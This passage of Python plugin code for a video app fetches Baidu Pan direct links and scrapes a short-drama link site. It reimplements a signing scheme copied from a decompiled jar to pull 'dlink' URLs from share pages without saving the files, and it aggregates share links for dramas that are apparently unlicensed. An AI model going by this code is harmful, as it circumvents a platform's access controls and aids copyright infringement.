        """CWP jar「百度无限」链路 getVideoUrl：share/list 签名直取 dlink，不转存、不删副本。"""
        self ._get_dlink_err =""
        try :
            ck =self .get_cookie ()
            bduss =xd_userid (ck )
            # 对齐 jar: l()=r('userId') 是账号 userId，拿不到为空串；
            # 绝不能用 BDUSS 兜底（BDUSS 当 userId 会让签名必错、share/list 无 dlink）。
            uid =self ._get_userid ()or ""
            t =str (int (time .time ()*1000 ))
            # rand = sha1(sha1(BDUSS) + userId + SALT_A + time + SALT_C)
            rand =xd_sha1 (xd_sha1 (bduss )+uid +xd_SALT_A +t +xd_SALT_C )
            devuid =urllib .parse .quote (xd_SALT_B ,safe ="")
            url =("https://pan.baidu.com/share/list?shareid=%s&uk=%s&fid=%s&sekey=%s"
            "&origin=dlna&devuid=%s&clienttype=1&channel=%s"
            "&version=13.37.3&time=%s&rand=%s"
            %(shareid ,uk ,fid ,sekey or "",
            devuid ,xd_BD_CHANNEL ,t ,rand ))
            h =self ._plain_headers ()
            d =xd_http (url ,headers =h ).json ({})or {}
            lst =d .get ("list")or []
            dlink =(lst [0 ].get ("dlink")if lst else "")or ""
            if not dlink :
                self ._get_dlink_err ="百度 share/list 无 dlink（errno=%s,%s）"%(d .get ("errno"),d .get ("err_msg")or d .get ("show_msg")or "")
                xd_log ("百度 share/list 失败","errno=%s"%d .get ("errno"),"uid=%s"%uid ,"fid=%s"%fid )
                return ""
                # 对齐 jar 的 k.b.b()：不跟随重定向，读 Location 作为真实直链
            return self ._resolve_dlink (dlink )
        except Exception as e :
            xd_log ("百度 get_dlink 失败",str (e )[:120 ])
            self ._get_dlink_err =str (e )[:120 ]
            return ""

    def _resolve_dlink (self ,dlink ,sekey =""):
        try :
            h =self ._plain_headers ()
            r =xd_http (dlink ,headers =h ,raw =True ,retry =0 ,allow_redirects =False )
            loc =r .headers .get ("location")or r .headers .get ("Location")or ""
            if loc .startswith ("http"):
                return loc 
            return dlink 
        except Exception :
            return dlink 

    def _get_userid (self ):
        """严格对齐 jar 的 l() = r(\"userId\")：只读配置里的 userId。

        重要：jar 的 userId 来自配置中心登录结果（形如 {\"userId\":\"6967755751\",...}），
        它不是百度 uk，也不是 BDUSS。签名 rand = sha1(sha1(BDUSS)+userId+SALT_A+time+SALT_C)
        必须用这个 userId，实测填错(空串/uk)会得到 errno=8001，填对则 errno=0。
        绝不能再用 gettemplatevariable 实时抓 uk 当 userId（那是错的，正是之前播放失败的根源）。
        """
        if getattr (self ,"_userid",""):
            return self ._userid 
        v =xd_kv_get ("baidu_userid","")or xd_kv_get ("baiduUserId","")or xd_kv_get ("userId","")
        if v :
            self ._userid =str (v ).strip ()
            return self ._userid 
            # 兜底：尝试从 Cookie 所在账号 JSON 里已缓存的 userId（set_cookie 时解析）
        acc =getattr (self ,"_account_userid","")
        if acc :
            self ._userid =acc 
            return self ._userid 
        return ""

    def scan_share (self ,share_url ,max_depth =3 ):
        info =xd_bd_parse_share (share_url )
        if not info :
            raise RuntimeError ("不是有效的百度分享链接（需要 pan.baidu.com/s/1xxx 格式）")
        surl ,pwd =info 
        if not self .get_cookie ():
            raise RuntimeError ("未配置百度 Cookie（BDUSS），请在配置 ext 的 baiduck 里填")
        sekey =self .verify_pwd (surl ,pwd )if pwd else ""
        shareid ,uk ,root_items =self .share_list (surl ,sekey )
        if not shareid or not uk :
            shareid ,uk ,root_items =self .share_list (surl ,"")
        if not shareid or not uk :
            raise RuntimeError ("百度分享解析失败（链接失效/提取码错误/账号被风控需验证）")
        self ._shareid ,self ._uk ,self ._sekey =shareid ,uk ,sekey 
        videos =[]
        queue =[("/",0 )]
        seen =set ()
        while queue and len (seen )<500 :
            path ,depth =queue .pop (0 )
            if path in seen :
                continue 
            seen .add (path )
            items =root_items if path =="/"and not seen .__len__ ()>1 else self .walk_list (shareid ,uk ,sekey ,path )
            for it in items :
                is_dir =it .get ("isdir")in (1 ,"1",True )
                if is_dir :
                    if depth <max_depth :
                        queue .append ((it .get ("path")or path ,depth +1 ))
                else :
                    fname =it .get ("filename")or ""
                    if not fname :
                        p =it .get ("path")or ""
                        fname =p .rsplit ("/",1 )[-1 ]if p else ""
                    if not xd_is_video_or_music (fname ,it .get ("size")or 0 ):
                        continue 
                    fid =str (it .get ("fs_id")or it .get ("fid")or "")
                    videos .append ({
                    "fid":fid ,
                    "file_name":fname ,
                    "size":it .get ("size")or 0 ,
                    "shareId":shareid ,"uk":uk ,"sekey":sekey ,
                    })
                    self ._fid_map [fid ]=(shareid ,uk ,sekey )
        if not videos :
            raise RuntimeError ("百度：没解析出可播放的视频（可能提取码错误或需登录）")
        return ("",videos )

    def play_from_info (self ,info ,resolution =None ):
        if isinstance (info ,str ):
            info =xd_jloads (info ,{})or {}
        fid =info .get ("fid")or ""
        shareid =info .get ("shareId")or self ._shareid 
        uk =info .get ("uk")or self ._uk 
        sekey =info .get ("sekey")if "sekey"in info else self ._sekey 
        url =self .get_dlink (fid ,shareid ,uk ,sekey )
        if not url :
            reason =getattr (self ,"_get_dlink_err","")or "Cookie 失效或文件已被清理"
            raise RuntimeError ("百度：%s"%reason )
        h =self ._plain_headers ()# 保留百度 UA + Cookie + Referer，dlink 鉴权必需（BDUSS/STOKEN/BTOKEN）
        # 断流优化(实测)：并发 16→8、单片 512→1024，请求压力降到约 1/4；配合分片退避重试自愈
        # 走 GO 代理时对齐 jar c.c：header 用 JSON 字符串（GO 代理从 URL 参数里解析）；
        # GO 不在线（OK影视 5.1.6）直出裸 dlink 时 header 用 dict（与 UC/夸克一致，
        # 播放器按 dict 应用鉴权头；直链时传 JSON 字符串会被忽略导致 403）。
        if not xd_should_direct (url ,info ):
            def _bd_refresh (_fid =fid ,_sid =shareid ,_uk =uk ,_sk =sekey ):
            # 直链过期(401/403/410/412)时本地代理调它重调 share/list 签名取新 dlink。
                try :
                    _u =self .get_dlink (_fid ,_sid ,_uk ,_sk )
                    if not _u :
                        return ("",{})
                    return (_u ,self ._plain_headers ())
                except Exception as _e :
                    xd_log ("百度刷新直链失败",str (_e )[:120 ])
                    return ("",{})
            play_url =xd_build_mt_url (url ,h ,info .get ("thread")or 8 ,
            info .get ("chunk")or 1024 ,refresh =_bd_refresh )
            # GO 在线：header 走 GO URL 参数里的 JSON 字符串（对齐 jar）；
            # 本地代理：header 已在代理侧注册，播放器侧用 dict（JSON 字符串会被忽略致 403）。
            hdr =xd_jdumps (h )if play_url .startswith (xd_GO_BASE )else h 
        else :
            play_url =url 
            hdr =h 
        return xd_jdumps ({"parse":0 ,"url":play_url ,
        "format":"application/octet-stream",
        "header":hdr })


xd_B =None 


def xd_baidu_get (cookie =None ):
    global xd_B 
    if xd_B is None :
        xd_B =xd_Baidu (cookie or "")
    elif cookie :
        xd_B .set_cookie (cookie )
    return xd_B 


def xd_baidu_detail_from_links (links ):
    b =xd_baidu_get ()
    if isinstance (links ,str ):
        links =[links ]
    play_from ,play_url =[],[]
    name ,content ="",""
    for i ,link in enumerate (links ):
        try :
            title ,videos =b .scan_share (link )
        except Exception as e :
            xd_log ("百度链接失败",link [:60 ],e )
            continue 
        if not videos :
            continue 
        if not name :
            name =title or "百度网盘视频"
        content +=link +"\n"
        vids =xd_dedup_videos (xd_sort_video_list (videos ))
        urls =[]
        for v in vids :
            obj ={"pan":"baidu","fid":v ["fid"],"shareId":v ["shareId"],
            "uk":v ["uk"],"sekey":v ["sekey"]}
            urls .append ("%s$%s"%(xd_fmt_video_name (v ["file_name"],v ["size"]),xd_jdumps (obj )))
        if urls :
            play_from .append ("%s-无限"%("百度#%d"%(i +1 )if len (links )>1 else "百度"))
            play_url .append ("#".join (urls ))
    if not play_from :
        raise RuntimeError ("百度：没解析出可播放的视频")
    return {"vod_name":name or "百度网盘视频",
    "vod_play_from":"$$$".join (play_from ),
    "vod_play_url":"$$$".join (play_url ),
    "vod_content":content }



    # =====================================================================
    # duanjuso.online 短剧资源站解析层（模板3.py 结构）
    # 数据全部来自站点 JSON API：
    #   /api/hot         短剧榜单（cover/genre/name/rank/tags）
    #   /api/manju       {"rebo":[...],"xinju":[...]}  漫剧榜单
    #   /api/daily_new?page=N   {"data":[{name,episodes,quark_url,baidu_url,source_no}],token,total_pages}
    #   /api/search?q=&page=&page_size=  {"data":[{id,name,episodes,quark_url,baidu_url,...}],token,total_pages}
    # 榜单条目没有网盘链接 -> 用名字回查 search 拿链接；search/daily 直接给出链接。
    # 夸克/百度链接全部交给上面木偶的 quark_detail_from_links / baidu_detail_from_links 解析。
    # =====================================================================
xd_SITE_TAG ="短剧资源"
xd_SITE_ROOT ="https://duanjuso.online"
xd_SITE_UA =("Mozilla/5.0 (Linux; Android 12; Mi 10) AppleWebKit/537.36 "
"(KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36")

xd_CLASSES =[
{"type_id":"hot","type_name":"热播榜单"},
{"type_id":"manju_rebo","type_name":"漫剧热播"},
{"type_id":"manju_xinju","type_name":"漫剧新剧"},
]
# 榜单/漫剧共用的"筛选"占位（站点无筛选项，仅为了满足内核接口）
xd_EMPTY_FILTER ={"key":"by","name":"排序",
"value":[{"n":"默认","v":""}]}

# 名字 -> 网盘链接 的进程内缓存，避免详情阶段重复搜索
xd_LINK_CACHE ={}
xd_LINK_CACHE_TTL =6 *3600 
# id/name -> 封面 缓存
xd_COVER_CACHE ={}
xd_COVER_TTL =24 *3600 


def xd_site_headers ():
    return {"User-Agent":xd_SITE_UA ,
    "Accept":"application/json, text/plain, */*",
    "Accept-Language":"zh-CN,zh;q=0.9",
    "Referer":xd_SITE_ROOT +"/"}


def xd_api (path ,timeout =18 ):
    """请求站点 JSON API，返回 dict（失败返回 {}）。"""
    url =path if str (path ).startswith ("http")else xd_SITE_ROOT +path 
    r =xd_http (url ,headers =xd_site_headers (),timeout =timeout ,retry =1 )
    d =r .json ({})or {}
    return d if isinstance (d ,dict )else {}


def xd_fix_site_pic (pic ):
    if not pic :
        return ""
    if pic .startswith ("//"):
        return "https:"+pic 
    if pic .startswith ("http"):
        return pic 
    if pic .startswith ("/"):
        return xd_SITE_ROOT +pic 
    return xd_SITE_ROOT +"/"+pic 


    # ---- 内置封面：无网络依赖，按剧名哈希选一张，保证每张卡片稳定有图（不裂图/不空白）----
xd_BUILTIN_COVERS =[
"data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAMgAAAEYCAIAAACWcy5SAAAFK0lEQVR42u3dS1ITXRgG4O4UW3AhgqgjLV0IBLDEC6n0CqTcQSQligMv+1ASbxOv+5BFxIlDsFDOSZ/L85RD6yecfnm/r/vHpL376FcDoa00i4VTILiBI0CwyGgUNkYhGot8lneHgMbCjoXGAsHC8o4dC4xCBAvBAjsW7gqpMVitM8COhR0LjQWWdzQWdizQWAgWggVB7wrtWGgsBAvBguA7ludYxFneHQJGIbk0Vquy0FgIFoIFEe4K7VhoLAQLwYLgO5bnWMRZ3h0CRiGChR0LNBaChbtCsGNhFFJpY3mrSDQWOS3vdiw0FoKFYEHwHctzLDQWGd0VOgQ0FnYsNBYIFpks70YhGgvBQrAg9I7lrSLRWOR0V+gQ0Fhk01gqC42FYGF5BzsWRiGCBYKFHQt3hWAUIljYsUBjkXRjtQoLjYUdC40FgoVgUfOO5b0b0FgIFpWPQo8b0FhktLw7BDQWdiw0FggWlnfqDZa3iiTS8s6Zpk8v//0vjB7+dEqnavce/HAK/xQmIROsZeRJws4K1ve687Qa7z8+eljvD+2gWTTV/omaqj+prfVs2737NTbW9HB1mV9uVN++MZCqIr9iAjvW/W81RWqt3xcwqmajHUhVba/B8h50T0/mik4P12o48Coaa/pszetZ/igs/Gcnzas4fbZW9rEPSu+qK16b5b26K1dwtvyiH5GeY+1+KbOunq/n8lJH975qLKmq/dWe00qrtVMYHBorfQf/WwC7+yfZveaUg1XU45MLXqHd/ZO+4nXwfL2kC+Ff6ZxZXUePLy37Cy+KaiySm4xGYWJz8Ohq8GwtM14HR1f9L526qkt7GYXiJViB58i1AuK1nO9iCbxr8n/GK+I9YxFXxCg0GQVLvARr2QvWi+vFxKvf7yXcjuXRe7h4NcGe1y/yD5ZcJRiv/C+KHStivOxY2OtDj0JvFZngZGxL2LGIqYffvREskSo6WCZhgqlaFBAsyUqxqOxYmH2nKeRxw/jO534jFTBV/X4vGktLpb6827ESi5Tfx5Iqyg/WeOdTdutUX9+FHUtLZRwsO1ZSkSrkchS1Y413PuY1+GK//n7vClVSMrOvoGthx7JO2bHOM022Pzx5eSPHSI23P5R0Idrx1vvyflwmF8hWL7qyUtV4QEq0xhrOi/zGJq9uZlNXJQ6NYhsrl6tVZKqMQgSrxDIota6a4j/9q9uaJ5yquU//yrq35l5VH41Vwad9dond+XbDuU9YLaW3kslWN5zXcOCDppIPhW4W3XCWQKpmlZx2O948ru1OePL6Vk+R8rih8LE4k6rY2vHGcVOryZvo1dVtzuo824p2rFO2rshrQLd5XO3ZtuONdw1NM3lzO2ieaidYwRImT4IVLGTCdGawuo23ToHg/CsdYt0VgmCRzSg0C9FYWN7RWGDHQmMhWCBYZHFXaMdCYyFY1D0KPW5AY5FNY7UKC42FHQuNBYJFJqPQJMSOhVGIYIFgYcfCXSEYhQgWdizQWFje0VgQqrFalYXGQrAQLIhwV2jHQmMhWAgWBN+xPMcizvLuEDAKMQrRWCBYCBY13xXasdBY5NJYrTNAY5HPjuU5FnGWd4eAUYhgYccCjYVg4a4Q7FgYhQgWCBbJL+92LDQWgoVgQegdy1tForHI6a7QIaCxyKaxVBYaC8Gi9uXdKERjIVgIFgTfsTxuQGOR0V2hQ0BjYcdCY0HoxvJWkVjesWNhxwLBQrCwY4G7QoxCBAvsWGgsLO+gsbBjobFAsEh4FPpFP2L4DRObor7/5THvAAAAAElFTkSuQmCC",
"data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAMgAAAEYCAIAAACWcy5SAAAEuUlEQVR42u3dT1ITQRwF4J6Ue4vhGLKXhUmOIwLqTvAEioAbU6XXUcuEA3gMMsgJ4soqF4IKncx0/76vXPonzDxfP6eCaX58eJQgtwerlYtAfiOXAMGinKMwOQrRWAgWggU2FoUEKzWuAo5CBAsbCzQWgoVggY2FxiJoY3lAisbCxkJjgWAhWNhYoLEQLMIehR6QYmPhKESwQLCwsdBYIFiUcBR6joWNhaMQwQLBwsZCY4FgIVjE3VgekKKxECwEC/JvLBcBjYVgIVhgY1FGsLyDFEchgkXso3BlY6GxECwEC7JvLM+x0FgU1FgekKKxsLHQWCBYCBY2FmgsSmgsz7HQWNhYaCwQLAQLGws0FoJF2KPQA1JsLByFCBYIFjYWGgsEC8Ei7sbygBSNhWAhWJB/Y7kIaCwEC8GC/BvLcyw0FoKFYEH+jeUioLEQLAQLbCzKCJbvhGY9weJGW28ubv8JV693XaU/arrjx67Cf4VJyP4tWEeClVJKW28vcv1WV8cSFj5YGfMkYb8bSVW5v7/GChcp1dUsX4ULVnvSQ5F0R7uCJVLilWFjNUF+9J6qX8kOcbVHYbpq4ZVstrFWqfofQ7uX7cmi+mtef2O17xZeledYge5f3dkaSZVXuA7ej9W3Sq9/tY3Vni68TsEKfbeqzJZ3kA5EbXehwudY7en8btfierbTX2nNPcca9rFyNr/PL7+e7fQVr3u+churAD3GS7BCxMtFsLFSWuU/TTZcXe3Z3MZyMuIoFK8+glXL+/jO5xXEqz2f1/JGv2o2VjW73sZyMroONpZ4CdYdpsn7b9XEq9+vJRfvx8o8vB4efs8zszQWDkfBquKfjYKlusJ++T5LZ5DDq/yb4r+KXK88W16wECkbS6rWu7HEYHiRWlUQLLSUo/Am3csn/UYqY6r6/Vo0lpaysUQq2MBKvhN6kEVVwx2p53FD92Jc3Jzq66uwscwpG0ukDKwqj8KUUvd8nD1Sm0xV9tcvWM6++o5CRMrG+vtpcjhuZ19LjFR3OK7pRjTLg3F9f13a2ZfS/j5MKrsFNhaCVWkB1FdXqeLP0ukOyrhb3cHEZ+mAjZUKKK1SalWwSrpzFacqRfi8wm5/iPev25/4vMLye2tg2Rpm1rMfhSE+orjbnw4mVVOfCV1Zb029ho1pLvcmKZjtj583/4cun01DXeSIz7E2f4+jpSpoY22yugJGKm5jbeyuh01VSqm5fDpJpLT9KVt7LfemrqdgZUuYPAlWtpAJ0y3BcmnIz/cV4l+FCBaCBTYWGgvBAsGikI3lv4pEYyFYCBbk31guAhoLwUKwIP/G8hwLjYVgIViQf2O5CGgsBAvBAhuLMoLlM6FxFCJY2FigsRAsBAtsLDQWYRvLA1I0FjYWGgsEC8HCxgKNRQmN5TkWGgsbC40FgoVgEXhjrWwsNBaCReyj0ANS1hMsGwtHIYKFYIGNhcZCsECwKGJjeUCKxkKwECzIv7FcBDQWgoVggY1FGcHyDlIchQgWNhZoLAQLwQIbixKC5TkWjkIECxsLNBaChWCBjYXGImxjeUCKxsLGQmOBYCFY2FigsRAswh6FHpBiY+EoRLBAsLCx0FggWJRwFHqOxRr8BHvKdT7aVrGpAAAAAElFTkSuQmCC",
"data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAMgAAAEYCAIAAACWcy5SAAAFEklEQVR42u3dz3IUVRQH4O4UjyWEAK7MhAUNDyFLQCyXVP4ZcOlDkA5VBAiwopQXaxZBy9IYS7g9fe8531dZSpzp++P8znTCTP/9y+0OSrsyTS4C5W24BMwysbqudxWYoQpdA1QhqhATC+xYqEJUIZhY2LFQhaAKMbGwY4EqRBViYoEdC1WIKgQTCzsWqhBUIYJFnh1rUoWYWFjeMbGg+I7lGqAKUYWoQlCFqEJMLLBjoQpRhWBiYcdCFYIqRLDIuGOpQkwsLO+YWFB+xwJViCpEsKD8jqUKmWPHsr1jeceORfYdC1QhqhDBgvI7lirExEKwUIVgYtHExHIfCxOLlnYsUIWoQgQLyu9YqhATC8s7JhaU37FAFaIKESwov2OpQkwsmlneJxMLE4t2diyYowot76hCBIvsO5YqxMRCsPCqEMrvWGBiYcdCFYIqRBUiWFB4x1KFmFhY3jGxoPyOBapwvU7vPLv8P7j94qGrdKF+5+SBq/C/wiRkgrWOPEnYxcFanaS+Cq/uPJ3vm++8eORVoVS19/1NrHSRMrr61ZjuOb8ajtb/P905+SFXsLYzBev1EpH6q1WaeG10XZ/ka/FU/ZHsFFd7I82s+tkj8aow+FlmyFb/3fg49jN8MxzW+cC2T340saQq12MTrLZPLnC2/HbD8ttIzIk1dV3IrzfDQSNj9SDk9Y95H+uskVSdOxsO3MeCrMv72bD/ZX/w/umqucdc847VR/r6yhO6f7paKl5nw36kg1CFdcVLFaaIl4ugCvup698Oe02PrrfDnirUjKhC8VoiWEHuyL0bdgPE692wG+QGaZifIYTZ62Mchx9Cf1W2fr39eobv3ceoQixegvUv3g9PwsRr2edSireKrLEcAxyKKlSOgtXa9MrMq8I6m7H5Q7kyea/I+uIV4FBMrHnlnVjOvrJIWd6Rqst2LFVYX6QmVYgpFbkKvx2fLBupgqla9rl4VRh4SkU4ER95Ul3xxTgRE6vCdcrvY9Xk1ri7nkjNmqr1PAuvCr3oa3jHUoUVRSrMcYS6835z3CseqXWmqvjjFyzdF64KvSqsKVJxziLafawb4/6Huz+1OKVujKHeIitgFX7xCUmVKown2inEfNfkrbGlN7fdGg+8a3IzX1vjYSOpOvTpX+A+1udh4BEutDNuHh/G/qvz291KP97s+hj5w+XiV2Gd5xc7VV2SH+nUdorhU9Xl+Uzo6+NRNalK8bHQYT/9659fmxVka3M8SnK1+2vPj7pkfr/3aIFIHT91uyG49Z9xtlR1aX81+fyk1zC6Ekbq832sq8+TPvNzH+89nO+bXzt+lvbCZv/HFH+efcGEZc6TYJVPmDz9rQpdjkuK8sF/hekXV+niYH0jWMzAr80w147lV5MxsWhlYvkn9phYCBaWd1eBOXYsUIWoQkwsKL9jmViYWAgWqhBMLASLvFXoPhYz7VigCmmmCidViIlFOzuWiYWJhWCRe3lXhcyzY4EqRBViYkH5HcvEwsRCsLC8Q/kdC1QhqhATC8rvWCYWJhaCheUdyu9YoApRhahCUIWoQhIHSxcyz45lYmHHQrCwvEP5HQtUIaoQEwvK71gmFiYWgoXlHcrvWKAKUYWYWGDHQhWiCsHEwo6FKgRViImFHQtUIaqQfFU4mViYWAgWlncovmO5BqhCVCEmFtixUIWoQjCxsGOhCkEVYmJhxwJViCrExAI7FqoQVQgmFnYsVCGoQkwssvgE9X14xC64TBgAAAAASUVORK5CYII=",
"data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAMgAAAEYCAIAAACWcy5SAAAEq0lEQVR42u3dy1ITWxSA4d0pH0WTgVN5BwFHykVJHg+rSDIRRH0Ip1KlJg/jwClYKrsve63vqzM8xQnd/1l70aV09/LFtwK1zVwChIWwEBZU96R0LgImFsJCWFB7x7JiYXnHUYiwQFgIC8s7mFgIi7RHoZMQEwvLOyYWCAthkXrHsmRhecdRSO6JZWBhYiEsLO9gYiEshAXCooXlvbO8Y2IhLIQFwqKN5d2Td0wshIWwoP6OZcXC8o6jkOwTy8jCxMKOhYkFwkJYJN6xrFhY3nEUIiwQFsLC8g4mFsIi7VHoJMTEwvKOiQXCQlgICyzvtBBWpywchQgLYYHlHRMLYYGwEBZZl3fv0sHEQlgIC4RFI8u7J++YWAgLYUH9HcuKheUdRyHCAmHRzI5lycLEQlikPgodhJhYtLS8uwiYWAgLYYGwsLxjYkHViWVg0c9RyMO2nxd//hdOj364SvfqTg6/uwr/FJPI/i6sI2GVUsr206LWlzo9Vlj6sCr2pDA/FQ5R1QBf38RKl5TRNVNVyP/iBCbWcaKJtb0d+QafvsoyumZdKUn+Gb2q32UnudpZjsLN7cInsWMFv5cZ2pqFn8rTvIub20Xsyz6L3dXmdj7hOToPfOUjH4Wbj3Of0I6FsIwrQytnWG3drZBteZfOJMS7CwEn1vrmPwfA4cFdc59ZWG3cocODu7HyCtaWnwqnlZewUuTlIjwirEBPe6ufJgOPrvXN3JN3JyOOQnkNH1aYk3B9PQ+Q1/p67g/62et5kN8286i2vnx9Xv9Lh7gjJpbFS1gPu/owD5PXuN+LsEwvYckrY1gxfroN9mOjJ+8YXfc/bug8b5jeU4kAN8WviuxXLw+62gjLwJpgUu3fFDuWQeUolJSwJJVckKPw3evduElVrGrc78XyHndKhbgjjkIHXz9hGVhTqyrGHYnzuOHizW6YpHqtapjvwlHo7LO8S8pBGPIoLKVcnOyqJzVkVdU/v7CcffGOQiRlYvV9mgx89kU9B0sp3cXJz3j/u7zfPmvrAy9Pd8FugR0LYQUdAPHGVeSJ1crdClmVo5D+wor7Opfl2dSHwfJsF/hdOpHf0rQ820+4qn3ot39FN822ply8HavVuxi+qpLnndCrydzL1dk+xzuh07xtfHU+flur832Sq91N/0en6i7XT8dJKtfjhnyGv8fZqiol5cQacnQlTCrvxBrsrqetqpTSLc93hVIur6pNr9XbvesprGqF6UlY1SIT04NhrYSF5Z1W+AurmFgIC2GBsLC8Y2JB7YllYGFi0dKOZWZhYiEshAXCopHl3UWgh7B0haMQYSEssLxjYiEsEBbCIu3y7k/NYGIhLIQFwqKR5d2Td0wshIWwoP6O1VmysLzjKERYICyEheUdTCwamFgGFiYWwsLyDiYWwkJYICws76QNS1c4ChEWwgLLOyYWqSeWkYWJhR2L3GHpCkchwkJYYHnHxEJYICyERdrl3bt0MLEQFsICYdHI8u7JOyYWwiL5UegkxMTC8k72sJSFoxBhISywvGNikXhiGViYWAgLyzuYWAgLYYGwsLyTNixd4ShEWAgLLO+YWAgLhEULO1bnV/rRg1/gf+LbN+jbcwAAAABJRU5ErkJggg==",
"data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAMgAAAEYCAIAAACWcy5SAAAECklEQVR42u3czVIUMRSA0WSKlfj3duwQeS8QWcnTOUyVbtsFVS6oGrQgyST3nrNGGCafN2m6oZYfW4HWzsomLNrbeQsQFsJCWCAshIWwQFgIC2FBQ2eluKWDiYWwEBYIizUO787umFgIC2GBsBAWma8KXRZiYiEshAXCQlgIC4SFsBAWtON5LDqFpSxshQgLYYGwEBbCAmEhLIQFwmJybulgYiEshAXCYpnDu7M7JhbCQlggLIRF5qtCl4WYWAgLYYGwEBbCAmEhLIQF7Xgei05hKQtbIcJCWCAshIWwQFgIC2GBsBAWGblXiImFsBAW9DhjOWJhYiEshAXCQlgIC5pySwcTC2EhLBAWwkJYICyERVqex8LEYqWJZWRhYiEshAXCYpXDO0dtl+9e/oB6/9u7JKw2MR37YJEJ6609vfwZFCasBj0pzOF9RFUjP7+JlS6pZ18o4ejKeEtnuzwf33G9/2ViSarXl86T105V2V7DqImVYyfcvpzP03f9Hn9u7VTl9QgrziqGb2unKq9NWNFWLnBbHptBWBGHQdShtVOVV9uD39KZpS4Ta/4B8P51/7A+rPeahbXGCtWHk+UVrC1XhXPlJawUeSGsLrvJ4NEVaTc0seyMwpKXsKJeVfXOK8xu6A+vvTKv7aJfXCaWnZGjE8vIeltepTSfXhFWJMjE2q4+hJlep/1ehGVzFJa8hEXDs5ewMLqEJa8V+MNrnS9XL5J+48KSlK1QVSaWpISFpLqEFeHOVL07bFcfYyRV7w4mlinlPTgWlocbZkvK81iqIn5Y9dthTFJdqxrzXThjmVLCkhRRz1jN95HeG1/UfdDh3aCyFUrKxFp3Nxy890XdB0sptdzuA46cr59W+//waGJB1rDWGgDxxlXkibXKaoWsylaIsCIOg6jjKv7EmnnlAleVYiucc/1iV1VKqeVmn2HL364n+slWvX0M/4ZnObzPs5YZqsp1VTjDiiap6mkr/JntSni7/nyKpPap3uSMP8cav8bZqippH5t5WukBoythUnkn1rBVT1tV8aDf37VvOL0y9ySs9oXpSVj/28c/IxOTsAwhh3eEBcJi6BnL3zHCxGKZiWVgYWIhLIQFwkJYCAuEhbBIyi0dTCyEhbBAWAgLYUFjnsfCxEJYCAt6nLEcsjCxEBbCAmEhLIQFwkJYCAuEhbDIyL1COoWlK2yFCAthgbAQFsICYSEshAXtuKWDiYWwEBYIC2GR+6rQRSEmFsJCWCAsFjm8O71jYiEshAXCQlgIC4SFsBAWCIvJuaVDp7B0ha0QYSEsEBbCQlggLISFsKAdt3QwsRAWwgJhISxyXxW6KMTEQlgIC4TFIod3p3dMLISFsEBYCAthgbAQFsICYSEsMvoDyqHwh5DP45MAAAAASUVORK5CYII=",
"data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAMgAAAEYCAIAAACWcy5SAAAEMElEQVR42u3dTW5TSxCAUdvyGnDYAJAIwRzDABaeCTAnkF82EGcVZoKQkJKg4Op7u6vOGT/xjPtTdd+GG5a7j0cLiLbe7/e+BcKtfAUIC2EhLBAWwqKwtcsGTCyEhbBAWAgLYUEs1w2YWAgLYYGwEBbCAmExAvdYmFgIi+pb4cJeiImFsBAWhJ+xHLEwsRAWwgJhISyEBbFcN2BiISyEBcJCWAgLhMUI3GNhYiEshAXCQliUfir0wipNwtIVtkKEhbBAWAgLYUEs1w2YWAgLYYGwEBbCAmExAvdYmFgIC2GBsBAWwoJgrhswsRAW1bdCb0JjYiEshAXxZyxHLEwshIWwQFgIC2GBsBiAeyxMLISFsEBYCAthQTDXDZhYCAthgbAQFqWfCr2wSpOwdIWtEGFR/YzFw1583j3+H/z8cORbutfy5v3Gt/CkmEQmrCl6Upiw2vakMIf3Kaqa4NfvemJdl5xYL6dd8pt6o2ulqpT/RxOr1gLXGV0rVRldwsqwokXaWqnK5xFWnlVM39byKvXh/VXf63ed9yy/UpVPKCyEZRjUHlorVfm0wkJYAw6Au0/PDa0oy8tc1w3HB6zQn7A2p7ezfPirRLcPtsL7C5txeuXghdXH8pp6dCVai1QT6/jLLrytKUdX+OcXlp3RU6G8KBXWNPtI67zS7IYm1n/m5Uv4x1Ohh8JD2mrx2JhjRUwsBy9hPexk1qNJbF4nKY5ZJpbpJSx5CUtewsLoirfe+1Po9qPrqbcSCRbFj4psa66/2iUsSTljoSoTS1LCkpStsFcXs74Ssjm9DazqIsXrLf52Q3dTKseK2AptfLZCVQlreueTHE1ij1Nz/S5shaaUsCTFX2Eleiw8325ef70bN6nzbZ6fo+HwblC1mVjusfpJKtNaZJtYPw7bTVo/9LX75MLqd4Vm3PuSVeWMhbDyDoB84yrzxBpltVJWZSukleXZu2eJf3tvQu9Lw33fpv2HjJJPrJ5XLnFVJbbCPtcvd1VVzli9rWL6qgod3vtZywpV1Xoq7GFFi1SV/6mwn0fFOkn9DutbvbAWi8Xbads6K1ZV3bAmy6tgUuXOWNOvetmqqk+sRtOrck/Cii9MT8IKi0xMwsLhnfF5S4c2YfmhydgKERbCAmEhLCo/FXooxMRCWAgLhIWwEBbEct2AiYWwEBYIC2EhLBAWI3CPhYmFsBAWNDhjeWEVEwthUXwrtBNiYiEshAXCQlgIC2K5bsDEQlgIC4SFsBAWCIsRuMfCxEJYCAuEhbAQFgRz3UCbsLwJja0QYSEsEBbCovJToYdCTCyEhbBAWAgLYYGwGIB7LEwshIWwQFgIC2FBMNcNmFgIC2FBgzOWF1YxsRAWxbdCOyEmFsJCWCAshIWwQFgMwD0WJhbCQlggLISFsCCY6wZMLISFsEBYCAthgbAYwS8PLRCmtv/69wAAAABJRU5ErkJggg==",
]


def xd_poster_url (name ):
    """按剧名哈希选一张内置 PNG 封面（base64 内嵌，永不依赖网络）。"""
    name =(name or "").strip ()or "短剧"
    try :
        h =hashlib .md5 (name .encode ("utf-8")).hexdigest ()
        idx =int (h [:8 ],16 )%len (xd_BUILTIN_COVERS )
        return xd_BUILTIN_COVERS [idx ]
    except Exception :
        return xd_BUILTIN_COVERS [0 ]if xd_BUILTIN_COVERS else ""


def xd_cover_or_poster (name ,cover =""):
    """有真实封面用真实封面；否则生成中文文字海报，保证卡片一定有图。"""
    if cover :
        return xd_fix_site_pic (cover )
    ck =xd_COVER_CACHE .get ((name or "").strip ())
    if ck :
        return ck [0 ]
    return xd_poster_url (name )


def xd_remember (name ,quark_url ,baidu_url ,cover ="",episodes =""):
